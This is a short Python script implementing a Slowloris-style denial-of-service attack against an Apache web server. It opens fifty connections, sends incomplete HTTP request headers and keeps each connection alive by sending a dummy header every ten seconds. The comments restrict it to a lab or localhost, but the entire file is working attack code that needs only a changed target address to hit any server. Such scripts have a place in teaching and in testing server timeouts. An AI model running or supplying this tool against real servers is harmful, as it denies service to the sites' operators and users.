# Slow client - opens many connections to local Apache and sends headers
# slowly, never finishing the request (Slowloris principle). LAB/localhost only.
import socket, time

TARGET, PORT, SOCKETS = "127.0.0.1", 80, 50
socks = []
for _ in range(SOCKETS):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4)
        s.connect((TARGET, PORT))
        s.send(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\n")   # NOTE: no final blank line
        socks.append(s)
    except: pass
print("Opened", len(socks), "slow connections. Holding... Ctrl+C to stop.")
try:
    while True:
        for s in socks:
            try: s.send(b"X-a: b\r\n")                     # keep-alive header
            except: pass
        time.sleep(10)
except KeyboardInterrupt:
    print("Stopped.")
